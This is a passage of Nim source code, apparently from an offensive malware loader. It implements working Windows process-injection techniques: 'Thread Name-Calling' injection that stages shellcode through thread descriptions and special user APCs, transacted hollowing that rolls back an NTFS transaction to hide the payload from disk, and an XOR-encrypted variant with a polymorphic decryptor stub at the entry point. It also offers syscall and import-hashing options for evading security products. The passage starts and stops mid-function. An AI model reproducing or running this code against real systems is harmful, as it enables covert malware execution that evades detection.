      if pGetThreadDesc == nil:
        when defined(VERBOSE):
          echo "[!] GetThreadDescription not found in kernelbase.dll"
        return false

      # RtlDispatchAPC — undocumented execution proxy (ntdll ordinal 8)
      let pRtlDispatchAPC = cast[PVOID](GetProcAddress(hNtdll, cast[LPCSTR](cast[uint](8))))
      if pRtlDispatchAPC == nil:
        when defined(VERBOSE):
          echo "[!] RtlDispatchAPC (ordinal 8) not found in ntdll"
        return false

      when defined(VERBOSE):
        echo "[+] Resolved: NtQueueApcThreadEx2, GetThreadDescription, RtlDispatchAPC"

      # === Step 1: Resume thread so the process initializes ===
      # GetThreadDescription lives in kernelbase.dll — the process must finish
      # LdrInitializeThunk before we can call it via APC.
      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        let resumeStatus = NtResumeThread(hThread, nil)
        if resumeStatus != 0:
          when defined(VERBOSE):
            echo &"[!] NtResumeThread failed: {resumeStatus:#x}"
          return false
      else:
        if ResumeThread(hThread) == cast[DWORD](-1):
          when defined(VERBOSE):
            echo &"[!] ResumeThread failed: {GetLastError()}"
          return false

      # Wait for process initialization (loader, DLLs, CRT)
      Sleep(2000)

      when defined(VERBOSE):
        echo "[+] Process resumed and initialized"

      # === Step 2: Get remote PEB address ===
      let pQueryProcess = cast[TncQueryProcessProc](GetProcAddress(hNtdll, "NtQueryInformationProcess"))
      if pQueryProcess == nil:
        when defined(VERBOSE):
          echo "[!] Failed to resolve NtQueryInformationProcess"
        return false

      var pbi: TncProcessBasicInfo
      var retLen: ULONG
      let pbiStatus = pQueryProcess(hProcess, cast[ULONG](0), cast[PVOID](addr pbi), cast[ULONG](sizeof(TncProcessBasicInfo)), addr retLen)
      if pbiStatus != 0:
        when defined(VERBOSE):
          echo &"[!] NtQueryInformationProcess failed: {pbiStatus:#x}"
        return false

      let pebAddr = cast[uint64](pbi.PebBaseAddress)
      let remotePtr = cast[PVOID](pebAddr + TncPebSpareOffset)

      when defined(VERBOSE):
        echo &"[*] Remote PEB: {pebAddr:#x}, output ptr: {cast[uint64](remotePtr):#x} (PEB+0x340)"

      # === Step 3: Set thread name to shellcode via NtSetInformationThread ===
      # Kernel stores this in ETHREAD.ThreadName (non-paged pool)
      var nameStr: TncUnicodeStr
      nameStr.Length = cast[uint16](shellcode.len)
      nameStr.MaximumLength = cast[uint16](shellcode.len)
      nameStr.Buffer = unsafeAddr shellcode[0]

      when defined(VERBOSE):
        echo &"[*] Setting thread name ({shellcode.len} bytes of shellcode)"

      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        let setStatus = NtSetInformationThread(
          hThread,
          cast[ULONG](TncThreadNameInformation),
          cast[PVOID](addr nameStr),
          cast[ULONG](sizeof(TncUnicodeStr))
        )
        if setStatus != 0:
          when defined(VERBOSE):
            echo &"[!] NtSetInformationThread failed: {setStatus:#x}"
          return false
      else:
        type TncSetInfoProc = proc(th: HANDLE, tic: ULONG, ti: PVOID, til: ULONG): NTSTATUS {.stdcall.}
        let pSetInfo = cast[TncSetInfoProc](GetProcAddress(hNtdll, "NtSetInformationThread"))
        if pSetInfo == nil:
          when defined(VERBOSE):
            echo "[!] Failed to resolve NtSetInformationThread"
          return false
        let setStatus = pSetInfo(hThread, cast[ULONG](TncThreadNameInformation), cast[PVOID](addr nameStr), cast[ULONG](sizeof(TncUnicodeStr)))
        if setStatus != 0:
          when defined(VERBOSE):
            echo &"[!] NtSetInformationThread failed: {setStatus:#x}"
          return false

      when defined(VERBOSE):
        echo "[+] Thread name set (shellcode stored in kernel pool)"

      # === Step 4: Queue APC #1 — GetThreadDescription ===
      # When this fires in the remote process:
      #   GetThreadDescription(NtCurrentThread(), &PEB.SpareUlongs)
      # → allocates heap buffer in remote process
      # → copies thread name (shellcode) from kernel pool to heap
      # → writes buffer pointer to PEB+0x340
      let ntCurrentThread = cast[PVOID](cast[uint](not 1'u))  # (HANDLE)(-2) pseudo-handle

      let apc1Status = pQueueApcEx2(
        hThread,
        cast[HANDLE](0),                  # no reserve
        cast[ULONG](TncSpecialUserApc),   # fires on any thread (non-alertable OK)
        pGetThreadDesc,                    # APC routine: GetThreadDescription
        ntCurrentThread,                   # arg1: NtCurrentThread() → this thread
        remotePtr,                         # arg2: output pointer location (PEB+0x340)
        cast[PVOID](0)                     # arg3: unused
      )
      if apc1Status != 0:
        when defined(VERBOSE):
          echo &"[!] APC #1 (GetThreadDescription) queue failed: {apc1Status:#x}"
        return false

      when defined(VERBOSE):
        echo "[+] APC #1 queued: GetThreadDescription(NtCurrentThread, PEB+0x340)"

      # === Step 5: Poll PEB+0x340 for the shellcode buffer pointer ===
      # GetThreadDescription writes the allocated PWSTR pointer here
      # Special User APC fires at next kernel-to-user transition
      var shellcodeAddr: PVOID = nil
      var bytesRead: SIZE_T

      for attempt in 0..<100:  # up to 10 seconds
        if ReadProcessMemory(hProcess, remotePtr, addr shellcodeAddr, cast[SIZE_T](sizeof(pointer)), addr bytesRead) != 0:
          if shellcodeAddr != nil:
            break
        Sleep(100)

      if shellcodeAddr == nil:
        when defined(VERBOSE):
          echo "[!] Timed out waiting for remote buffer pointer at PEB+0x340"
        return false

      when defined(VERBOSE):
        echo &"[+] Remote shellcode buffer: {cast[uint64](shellcodeAddr):#x} (heap allocation)"

      # === Step 6: Change protection from RW to RX ===
      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        var baseAddr: PVOID = shellcodeAddr
        var regionSize: SIZE_T = cast[SIZE_T](shellcode.len)
        var oldProtect: ULONG
        let protStatus = NtProtectVirtualMemory(
          hProcess,
          addr baseAddr,
          addr regionSize,
          PAGE_EXECUTE_READ,
          addr oldProtect
        )
        if protStatus != 0:
          when defined(VERBOSE):
            echo &"[!] NtProtectVirtualMemory failed: {protStatus:#x}"
          return false
      else:
        var oldProtect: DWORD
        if VirtualProtectEx(hProcess, shellcodeAddr, shellcode.len, PAGE_EXECUTE_READ, addr oldProtect) == 0:
          when defined(VERBOSE):
            echo &"[!] VirtualProtectEx failed: {GetLastError()}"
          return false

      when defined(VERBOSE):
        echo "[+] Buffer protection changed to RX"

      # === Step 7: Queue APC #2 — execute via RtlDispatchAPC ===
      # RtlDispatchAPC(NormalRoutine, NormalContext, SystemArgument1)
      # → calls NormalRoutine(NormalContext)
      # → SystemArgument1 = (void*)(-1) skips activation context
      let apc2Status = pQueueApcEx2(
        hThread,
        cast[HANDLE](0),                  # no reserve
        cast[ULONG](TncSpecialUserApc),   # fires on any thread
        pRtlDispatchAPC,                  # APC routine: RtlDispatchAPC
        shellcodeAddr,                    # arg1: shellcode address (NormalRoutine)
        cast[PVOID](0),                   # arg2: 0 (NormalContext)
        cast[PVOID](cast[uint](not 0'u))  # arg3: (void*)(-1) skip activation ctx
      )
      if apc2Status != 0:
        when defined(VERBOSE):
          echo &"[!] APC #2 (RtlDispatchAPC) queue failed: {apc2Status:#x}"
        return false

      when defined(VERBOSE):
        echo "[+] APC #2 queued: RtlDispatchAPC → shellcode execution"
        echo "[+] Thread Name-Calling injection complete"

      return true



#═══════════════════════════════════════════════════════════════
# TRANSACTED HOLLOWING: NTFS transaction-based section mapping
#═══════════════════════════════════════════════════════════════
# Uses NTFS transactions to create a file-backed memory section.
# The file is rolled back (never persists on disk) but the section
# remains valid. Replaces VirtualAllocEx with NtMapViewOfSection.
#═══════════════════════════════════════════════════════════════

when defined(LOADER):
  when USE_TRANSACTED_HOLLOWING:

    # Dynamic function types for transaction APIs (loaded at runtime to avoid IAT entries)
    type
      CreateTransactionProc = proc(
        lpTransactionAttributes: LPSECURITY_ATTRIBUTES,
        UOW: pointer, CreateOptions: DWORD, IsolationLevel: DWORD,
        IsolationFlags: DWORD, Timeout: DWORD,
        Description: LPWSTR): HANDLE {.stdcall.}

      CreateFileTransactedWProc = proc(
        lpFileName: LPCWSTR, dwDesiredAccess: DWORD,
        dwShareMode: DWORD, lpSecurityAttributes: LPSECURITY_ATTRIBUTES,
        dwCreationDisposition: DWORD, dwFlagsAndAttributes: DWORD,
        hTemplateFile: HANDLE, hTransaction: HANDLE,
        pusMiniVersion: pointer,
        lpExtendedParameter: pointer): HANDLE {.stdcall.}

      RollbackTransactionProc = proc(
        TransactionHandle: HANDLE): WINBOOL {.stdcall.}

    proc createTransactedSection(shellcode: openArray[byte]): HANDLE =
      ## Create a memory section from a transacted file, then rollback.
      ## Returns section handle (shellcode data persists in section despite rollback).

      when defined(VERBOSE):
        echo "[*] Creating transacted section for shellcode"

      # Step 1: Dynamically resolve transaction APIs
      let hKtm = LoadLibraryA("ktmw32.dll")
      if hKtm == 0:
        when defined(VERBOSE):
          echo &"[!] Failed to load ktmw32.dll: {GetLastError()}"
        return INVALID_HANDLE_VALUE

      let hK32 = GetModuleHandleA("kernel32.dll")

      let pCreateTransaction = cast[CreateTransactionProc](
        GetProcAddress(hKtm, "CreateTransaction"))
      let pCreateFileTransactedW = cast[CreateFileTransactedWProc](
        GetProcAddress(hK32, "CreateFileTransactedW"))
      let pRollbackTransaction = cast[RollbackTransactionProc](
        GetProcAddress(hKtm, "RollbackTransaction"))

      if pCreateTransaction == nil or pCreateFileTransactedW == nil or pRollbackTransaction == nil:
        when defined(VERBOSE):
          echo "[!] Failed to resolve transaction APIs"
        return INVALID_HANDLE_VALUE

      when defined(VERBOSE):
        echo "[+] Resolved transaction APIs from ktmw32.dll + kernel32.dll"

      # Step 2: Create NTFS transaction
      let hTransaction = pCreateTransaction(nil, nil, 0, 0, 0, 0, nil)
      if hTransaction == INVALID_HANDLE_VALUE:
        when defined(VERBOSE):
          echo &"[!] CreateTransaction failed: {GetLastError()}"
        return INVALID_HANDLE_VALUE

      when defined(VERBOSE):
        echo "[+] Created NTFS transaction"

      # Step 3: Get temp path and create transacted file
      var tempPath: array[MAX_PATH, WCHAR]
      var tempFile: array[MAX_PATH, WCHAR]
      discard GetTempPathW(MAX_PATH, addr tempPath[0])
      discard GetTempFileNameW(addr tempPath[0], cast[LPCWSTR](newWideCString("TH").toWideCString()), 0, addr tempFile[0])

      let hFile = pCreateFileTransactedW(
        addr tempFile[0],
        GENERIC_WRITE or GENERIC_READ,
        0,
        nil,
        CREATE_ALWAYS,
        FILE_ATTRIBUTE_NORMAL,
        0,
        hTransaction,
        nil,
        nil
      )

      if hFile == INVALID_HANDLE_VALUE:
        when defined(VERBOSE):
          echo &"[!] CreateFileTransactedW failed: {GetLastError()}"
        CloseHandle(hTransaction)
        return INVALID_HANDLE_VALUE

      when defined(VERBOSE):
        echo "[+] Created transacted file"

      # Step 4: Write shellcode to transacted file
      var written: DWORD
      if WriteFile(hFile, unsafeAddr shellcode[0], cast[DWORD](shellcode.len),
                   addr written, nil) == 0:
        when defined(VERBOSE):
          echo &"[!] WriteFile failed: {GetLastError()}"
        CloseHandle(hFile)
        discard pRollbackTransaction(hTransaction)
        CloseHandle(hTransaction)
        return INVALID_HANDLE_VALUE

      when defined(VERBOSE):
        echo &"[+] Wrote {written} bytes to transacted file"

      # Step 5: Create section from transacted file (SEC_COMMIT for raw shellcode)
      var hSection: HANDLE
      var maxSize: LARGE_INTEGER
      maxSize.QuadPart = shellcode.len.int64
      var status: NTSTATUS

      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        # PAGE_READWRITE (not EXECUTE) — transacted file handles reject execute protection.
        # Execute permission is applied later via NtProtectVirtualMemory after mapping.
        status = NtCreateSection(
          addr hSection,
          ULONG(SECTION_ALL_ACCESS),
          nil,
          addr maxSize,
          ULONG(PAGE_READWRITE),
          ULONG(SEC_COMMIT),
          hFile
        )
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtCreateSection failed: {status:#x}"
          CloseHandle(hFile)
          discard pRollbackTransaction(hTransaction)
          CloseHandle(hTransaction)
          return INVALID_HANDLE_VALUE
      else:
        # WinAPI fallback: CreateFileMappingW
        # Note: PAGE_READWRITE (not EXECUTE) — transacted files reject execute protection.
        # Execute permission is applied later via VirtualProtectEx after mapping.
        hSection = CreateFileMappingW(
          hFile,
          nil,
          PAGE_READWRITE,
          0,
          cast[DWORD](shellcode.len),
          nil
        )
        if hSection == 0:
          when defined(VERBOSE):
            echo &"[!] CreateFileMappingW failed: {GetLastError()}"
          CloseHandle(hFile)
          discard pRollbackTransaction(hTransaction)
          CloseHandle(hTransaction)
          return INVALID_HANDLE_VALUE

      when defined(VERBOSE):
        echo "[+] Created section from transacted file"

      # Step 6: Close file handle (section holds reference)
      CloseHandle(hFile)

      # Step 7: Rollback transaction — file disappears from disk
      if pRollbackTransaction(hTransaction) == 0:
        when defined(VERBOSE):
          echo &"[!] RollbackTransaction failed: {GetLastError()}"
        # Non-fatal: section is still valid, file just stays on disk
      else:
        when defined(VERBOSE):
          echo "[+] Transaction rolled back — file removed from disk"

      CloseHandle(hTransaction)
      return hSection


    proc transactedHollow*(pi: PROCESS_INFORMATION, shellcode: openArray[byte]): bool =
      ## Main transacted hollowing orchestration.
      ## Maps shellcode via transacted section into target process,
      ## writes jump stub at entry point, resumes thread.

      when defined(VERBOSE):
        echo "[*] Starting Transacted Hollowing technique"
        echo &"[*] Target process: PID {pi.dwProcessId}"

      var
        nBytes: SIZE_T
        tmp: ULONG
        status: NTSTATUS

      # Step 1: Create transacted section containing shellcode
      let hSection = createTransactedSection(shellcode)
      if hSection == INVALID_HANDLE_VALUE or hSection == 0:
        when defined(VERBOSE):
          echo "[!] Failed to create transacted section"
        return false

      # Step 2: Map section locally, then allocate + write + protect in target.
      # Transacted file sections can only be PAGE_READWRITE (no execute).
      # So we map locally to read shellcode, then use alloc+write for a proper RX region.
      var remoteBase: PVOID = nil

      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        # Map locally via NtMapViewOfSection to read shellcode from section
        var localBase: PVOID = nil
        var localViewSize: SIZE_T = 0
        status = NtMapViewOfSection(
          hSection,
          cast[HANDLE](-1),  # NtCurrentProcess
          addr localBase,
          ULONG(0),
          SIZE_T(0),
          nil,
          addr localViewSize,
          ViewUnmap,
          ULONG(0),
          ULONG(PAGE_READONLY)
        )
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtMapViewOfSection (local) failed: {status:#x}"
          CloseHandle(hSection)
          return false

        when defined(VERBOSE):
          echo &"[+] Mapped section locally at: {cast[uint64](localBase):#x}"

        # Allocate RW memory in target process
        var allocSize = cast[SIZE_T](shellcode.len)
        remoteBase = nil
        status = NtAllocateVirtualMemory(
          pi.hProcess,
          addr remoteBase,
          0,
          addr allocSize,
          MEM_COMMIT or MEM_RESERVE,
          PAGE_READWRITE
        )
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtAllocateVirtualMemory failed: {status:#x}"
          discard NtUnmapViewOfSection(cast[HANDLE](-1), localBase)
          CloseHandle(hSection)
          return false

        # Write shellcode from local section mapping to target
        status = NtWriteVirtualMemory(
          pi.hProcess,
          remoteBase,
          localBase,
          shellcode.len,
          addr nBytes
        )
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtWriteVirtualMemory (shellcode) failed: {status:#x}"
          discard NtUnmapViewOfSection(cast[HANDLE](-1), localBase)
          CloseHandle(hSection)
          return false

        # Protect shellcode to RX
        var scProtAddr = remoteBase
        var scProtSize = cast[SIZE_T](shellcode.len)
        var oldProtSc: ULONG
        status = NtProtectVirtualMemory(
          pi.hProcess,
          addr scProtAddr,
          addr scProtSize,
          PAGE_EXECUTE_READ,
          addr oldProtSc
        )
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtProtectVirtualMemory (shellcode RX) failed: {status:#x}"
          discard NtUnmapViewOfSection(cast[HANDLE](-1), localBase)
          CloseHandle(hSection)
          return false

        # Unmap local view
        discard NtUnmapViewOfSection(cast[HANDLE](-1), localBase)

        when defined(VERBOSE):
          echo &"[+] Shellcode written to target at: {cast[uint64](remoteBase):#x} (RX)"
      else:
        # WinAPI fallback: map locally then copy via WriteProcessMemory
        let localMap = MapViewOfFile(hSection, FILE_MAP_READ, 0, 0, 0)
        if localMap == nil:
          when defined(VERBOSE):
            echo &"[!] MapViewOfFile failed: {GetLastError()}"
          CloseHandle(hSection)
          return false

        # Allocate in target process
        var allocSize = cast[SIZE_T](shellcode.len)
        remoteBase = VirtualAllocEx(
          pi.hProcess,
          nil,
          allocSize,
          MEM_COMMIT or MEM_RESERVE,
          PAGE_READWRITE
        )
        if remoteBase == nil:
          when defined(VERBOSE):
            echo "[!] VirtualAllocEx failed"
          discard UnmapViewOfFile(localMap)
          CloseHandle(hSection)
          return false

        # Write shellcode from local mapping to remote
        if WriteProcessMemory(pi.hProcess, remoteBase, localMap, allocSize, addr nBytes) == 0:
          when defined(VERBOSE):
            echo "[!] WriteProcessMemory failed"
          discard UnmapViewOfFile(localMap)
          CloseHandle(hSection)
          return false

        # Change to RX
        var oldProt: DWORD
        if VirtualProtectEx(pi.hProcess, remoteBase, allocSize, PAGE_EXECUTE_READ, addr oldProt) == 0:
          when defined(VERBOSE):
            echo "[!] VirtualProtectEx (RX) failed"

        discard UnmapViewOfFile(localMap)

        when defined(VERBOSE):
          echo &"[+] Shellcode written to target at: {cast[uint64](remoteBase):#x} (RX)"

      CloseHandle(hSection)

      # Step 3: Get PEB address
      var bi: PROCESS_BASIC_INFORMATION

      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        status = NtQueryInformationProcess(
          pi.hProcess,
          0,  # ProcessBasicInformation
          addr bi,
          cast[ULONG](sizeof(bi)),
          addr tmp
        )
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtQueryInformationProcess failed: {status:#x}"
          return false
      else:
        when defined(iatHashing):
          let pNtQueryInformationProcess = cast[TNtQueryInformationProcess](
            getNtQueryInformationProcess()
          )
          if pNtQueryInformationProcess == nil:
            when defined(VERBOSE):
              echo "[!] Failed to get NtQueryInformationProcess address"
            return false
        else:
          let hNtdll = GetModuleHandleA("ntdll.dll")
          let pNtQueryInformationProcess = cast[TNtQueryInformationProcess](
            GetProcAddress(hNtdll, "NtQueryInformationProcess")
          )
          if pNtQueryInformationProcess == nil:
            when defined(VERBOSE):
              echo "[!] Failed to get NtQueryInformationProcess address"
            return false

        status = pNtQueryInformationProcess(
          pi.hProcess,
          0,
          addr bi,
          cast[ULONG](sizeof(bi)),
          addr tmp
        )
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtQueryInformationProcess failed: {status:#x}"
          return false

      when defined(VERBOSE):
        echo &"[+] PEB base address: {cast[int](bi.PebBaseAddress):#x}"

      # Step 4: Read image base from PEB+0x10
      var imageBaseBytes: array[8, byte]
      var ptrImageBaseAddress = cast[PVOID](cast[int64](bi.PebBaseAddress) + 0x10)

      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        status = NtReadVirtualMemory(
          pi.hProcess,
          ptrImageBaseAddress,
          addr imageBaseBytes,
          sizeof(PVOID),
          addr nBytes
        )
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtReadVirtualMemory (image base) failed: {status:#x}"
          return false
      else:
        if ReadProcessMemory(pi.hProcess, ptrImageBaseAddress, addr imageBaseBytes,
                            sizeof(PVOID), addr nBytes) == 0:
          when defined(VERBOSE):
            echo "[!] ReadProcessMemory (image base) failed"
          return false

      var imageBaseAddress = cast[PVOID](cast[int64](imageBaseBytes))

      when defined(VERBOSE):
        echo &"[+] Image base: {cast[int](imageBaseAddress):#x}"

      # Step 5: Read PE headers
      var peData: array[0x200, byte]

      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        status = NtReadVirtualMemory(
          pi.hProcess,
          imageBaseAddress,
          addr peData,
          len(peData),
          addr nBytes
        )
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtReadVirtualMemory (PE headers) failed: {status:#x}"
          return false
      else:
        if ReadProcessMemory(pi.hProcess, imageBaseAddress, addr peData,
                            len(peData), addr nBytes) == 0:
          when defined(VERBOSE):
            echo "[!] ReadProcessMemory (PE headers) failed"
          return false

      # Step 6: Parse entry point
      var e_lfanew: uint32
      copyMem(addr e_lfanew, addr peData[0x3c], 4)

      var entrypointRva: uint32
      copyMem(addr entrypointRva, addr peData[cast[int](e_lfanew + 0x28)], 4)

      var entrypointAddress = cast[PVOID](cast[uint64](imageBaseAddress) + entrypointRva)

      when defined(VERBOSE):
        echo &"[+] Entry point RVA: {entrypointRva:#x}"
        echo &"[+] Entry point address: {cast[uint64](entrypointAddress):#x}"

      # Step 7: Build 12-byte jump stub (mov rax, remoteBase; jmp rax)
      var jumpStub: array[12, byte]
      jumpStub[0] = 0x48  # REX.W prefix
      jumpStub[1] = 0xB8  # mov rax, imm64
      copyMem(addr jumpStub[2], addr remoteBase, 8)
      jumpStub[10] = 0xFF  # jmp rax
      jumpStub[11] = 0xE0

      when defined(VERBOSE):
        echo &"[*] Jump stub: mov rax, {cast[uint64](remoteBase):#x}; jmp rax"

      # Step 8: Protect entry point to RW
      var protectAddress = entrypointAddress
      var stubLength = cast[SIZE_T](len(jumpStub))
      var oldProtect: ULONG

      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        status = NtProtectVirtualMemory(
          pi.hProcess,
          addr protectAddress,
          addr stubLength,
          PAGE_READWRITE,
          addr oldProtect
        )
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtProtectVirtualMemory (entry point RW) failed: {status:#x}"
          return false
      else:
        var oldProtEp: DWORD
        if VirtualProtectEx(pi.hProcess, entrypointAddress, stubLength,
                           PAGE_READWRITE, addr oldProtEp) == 0:
          when defined(VERBOSE):
            echo "[!] VirtualProtectEx (entry point RW) failed"
          return false
        oldProtect = cast[ULONG](oldProtEp)

      # Step 9: Write jump stub to entry point (only 12 bytes!)
      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        status = NtWriteVirtualMemory(
          pi.hProcess,
          entrypointAddress,
          addr jumpStub[0],
          len(jumpStub),
          addr nBytes
        )
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtWriteVirtualMemory (stub) failed: {status:#x}"
          return false
      else:
        if WriteProcessMemory(pi.hProcess, entrypointAddress, addr jumpStub[0],
                             len(jumpStub), addr nBytes) == 0:
          when defined(VERBOSE):
            echo "[!] WriteProcessMemory (stub) failed"
          return false

      when defined(VERBOSE):
        echo &"[+] Wrote 12-byte jump stub to entry point"

      # Step 10: Protect entry point to RX
      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        status = NtProtectVirtualMemory(
          pi.hProcess,
          addr protectAddress,
          addr stubLength,
          PAGE_EXECUTE_READ,
          addr tmp
        )
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtProtectVirtualMemory (entry point RX) failed: {status:#x}"
          return false
      else:
        var tmpProt: DWORD
        if VirtualProtectEx(pi.hProcess, entrypointAddress, stubLength,
                           PAGE_EXECUTE_READ, addr tmpProt) == 0:
          when defined(VERBOSE):
            echo "[!] VirtualProtectEx (entry point RX) failed"
          return false

      when defined(VERBOSE):
        echo "[+] Entry point protected to RX"

      # Step 11: Resume thread
      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        status = NtResumeThread(pi.hThread, addr tmp)
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtResumeThread failed: {status:#x}"
          return false
      else:
        let resumeResult = ResumeThread(pi.hThread)
        if resumeResult == cast[DWORD](-1):
          when defined(VERBOSE):
            echo "[!] ResumeThread failed"
          return false

      when defined(VERBOSE):
        echo "[+] Resumed process — shellcode executing via section mapping"

      return true


    # ═══════════════════════════════════════════════════════════
    # TRANSACTED HOLLOWING + CARO-KANN INLINE (polymorphic XOR)
    # ═══════════════════════════════════════════════════════════
    when USE_CARO_INLINE:
      proc transactedHollowCaroKannXor2*(pi: PROCESS_INFORMATION, shellcode: seq[byte],
                                          xorKey: uint32, sleepMs: DWORD): bool =
        ## Transacted Hollowing + Caro-Inline: two-stage encrypted injection
        ## 1. Stage shellcode via transacted section (anti-forensics)
        ## 2. Write encrypted shellcode to RW allocation in target
        ## 3. Write polymorphic decryptor stub to entry point
        ## Stub decrypts shellcode RW→RX, then jumps to it

        when defined(VERBOSE):
          echo "[*] Starting Transacted Hollowing + Caro-Kann Inline"
          echo &"[*] Target process: PID {pi.dwProcessId}"
          echo &"[*] XOR key: {xorKey:#x}, Sleep: {sleepMs}ms"

        var
          nBytes: SIZE_T
          tmp: ULONG
          status: NTSTATUS

        # Step 1: Encrypt shellcode with XOR32
        let encryptedShellcode = xorEncrypt32(shellcode, xorKey)

        when defined(VERBOSE):
          echo &"[+] Encrypted {encryptedShellcode.len} bytes with XOR32"

        # Step 2: Allocate RW memory in target for encrypted shellcode
        var payloadAddr: PVOID = nil
        var payloadSize: SIZE_T = cast[SIZE_T](encryptedShellcode.len)

        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          status = NtAllocateVirtualMemory(
            pi.hProcess, addr payloadAddr, 0, addr payloadSize,
            MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE
          )
          if status != 0:
            when defined(VERBOSE):
              echo &"[!] NtAllocateVirtualMemory (payload) failed: {status:#x}"
            return false
        else:
          payloadAddr = VirtualAllocEx(pi.hProcess, nil, payloadSize,
                                       MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
          if payloadAddr == nil:
            when defined(VERBOSE):
              echo "[!] VirtualAllocEx (payload) failed"
            return false

        when defined(VERBOSE):
          echo &"[+] Allocated RW memory for encrypted shellcode at: {cast[uint64](payloadAddr):#x}"

        # Step 3: Write encrypted shellcode to target
        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          status = NtWriteVirtualMemory(
            pi.hProcess, payloadAddr,
            unsafeAddr encryptedShellcode[0],
            encryptedShellcode.len, addr nBytes
          )
          if status != 0:
            when defined(VERBOSE):
              echo &"[!] NtWriteVirtualMemory (payload) failed: {status:#x}"
            return false
        else:
          if WriteProcessMemory(pi.hProcess, payloadAddr,
                               unsafeAddr encryptedShellcode[0],
                               encryptedShellcode.len, addr nBytes) == 0:
            when defined(VERBOSE):
              echo "[!] WriteProcessMemory (payload) failed"
            return false

        when defined(VERBOSE):
          echo &"[+] Wrote {nBytes} bytes encrypted shellcode"

        # Step 4: Resolve Sleep and NtProtectVirtualMemory addresses for stub
        when defined(iatHashing):
          let sleepAddr = cast[pointer](getSleep())
          when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
            let ntProtectAddr = cast[pointer](GetProcAddress(
              GetModuleHandleA("ntdll.dll"), "NtProtectVirtualMemory"))
          else:
            let ntProtectAddr = cast[pointer](getVirtualProtect())
        else:
          let sleepAddr = cast[pointer](GetProcAddress(
            GetModuleHandleA("kernel32.dll"), "Sleep"))
          when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
            let ntProtectAddr = cast[pointer](GetProcAddress(
              GetModuleHandleA("ntdll.dll"), "NtProtectVirtualMemory"))
          else:
            let ntProtectAddr = cast[pointer](GetProcAddress(
              GetModuleHandleA("kernel32.dll"), "VirtualProtect"))

        # Step 5: Generate polymorphic Caro-Kann stub
        let stubData = generateCaroKannStub(
          payloadAddr, encryptedShellcode.len, xorKey,
          sleepMs, sleepAddr, ntProtectAddr
        )

        when defined(VERBOSE):
          echo &"[+] Generated {stubData.len} byte polymorphic stub"

        # Step 6: PEB parsing — find entry point (same as plain transacted hollowing)
        var bi: PROCESS_BASIC_INFORMATION

        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          status = NtQueryInformationProcess(
            pi.hProcess, 0, addr bi, cast[ULONG](sizeof(bi)), addr tmp)
          if status != 0:
            when defined(VERBOSE):
              echo &"[!] NtQueryInformationProcess failed: {status:#x}"
            return false
        else:
          when defined(iatHashing):
            let pNtQIP = cast[TNtQueryInformationProcess](getNtQueryInformationProcess())
          else:
            let pNtQIP = cast[TNtQueryInformationProcess](
              GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtQueryInformationProcess"))
          if pNtQIP == nil:
            return false
          status = pNtQIP(pi.hProcess, 0, addr bi, cast[ULONG](sizeof(bi)), addr tmp)
          if status != 0:
            return false

        # Read image base from PEB+0x10
        var imageBaseBytes: array[8, byte]
        var ptrImageBase = cast[PVOID](cast[int64](bi.PebBaseAddress) + 0x10)

        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          status = NtReadVirtualMemory(pi.hProcess, ptrImageBase, addr imageBaseBytes, sizeof(PVOID), addr nBytes)
          if status != 0: return false
        else:
          if ReadProcessMemory(pi.hProcess, ptrImageBase, addr imageBaseBytes, sizeof(PVOID), addr nBytes) == 0:
            return false

        var imageBaseAddress = cast[PVOID](cast[int64](imageBaseBytes))

        # Parse PE headers for entry point
        var peData: array[0x200, byte]
        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          status = NtReadVirtualMemory(pi.hProcess, imageBaseAddress, addr peData, len(peData), addr nBytes)
          if status != 0: return false
        else:
          if ReadProcessMemory(pi.hProcess, imageBaseAddress, addr peData, len(peData), addr nBytes) == 0:
            return false

        var e_lfanew: uint32
